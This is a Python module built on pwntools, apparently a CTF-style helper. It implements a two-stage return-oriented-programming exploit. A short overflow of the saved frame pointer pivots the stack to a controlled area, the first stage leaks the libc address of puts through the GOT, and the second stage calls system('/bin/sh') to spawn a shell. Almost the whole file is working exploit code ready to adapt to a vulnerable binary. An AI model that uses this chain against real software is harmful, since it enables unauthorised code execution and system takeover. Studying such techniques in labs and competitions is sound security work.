"""Short overflow -> stack pivot with leave;ret -> leak libc -> system.

If you can only reach the saved frame pointer (or change a byte of it),
point it at a fake stack you control (e.g. in .bss), and the next
leave;ret moves rsp there. Stage 1 on the fake stack: puts(got[puts]) and
return to main. Stage 2: compute libc base and call system("/bin/sh").
Add a lone `ret` before system if the remote crashes on movaps alignment.
"""
from pwn import ELF, ROP, context, flat, log, p64, u64

context.arch = "amd64"


def stage1(elf, fake_stack):
    rop = ROP(elf)
    rop.puts(elf.got["puts"])
    rop.raw(elf.symbols["main"])
    # first qword is popped into rbp by `leave`
    return flat(fake_stack + 0x800, rop.chain())


def parse_leak(line):
    return u64(line.strip().ljust(8, b"\x00"))


def stage2(elf, libc, leak):
    libc.address = leak - libc.symbols["puts"]
    log.success(f"libc @ {hex(libc.address)}")
    rop = ROP([elf, libc])
    ret = rop.find_gadget(["ret"])[0]
    rop.raw(ret)
    rop.system(next(libc.search(b"/bin/sh\x00")))
    return rop.chain()


def pivot_payload(elf, offset_to_rbp, fake_stack):
    """Overwrite saved rbp with the fake stack, then return into leave;ret."""
    leave_ret = ROP(elf).find_gadget(["leave", "ret"])[0]
    return b"A" * offset_to_rbp + p64(fake_stack) + p64(leave_ret)
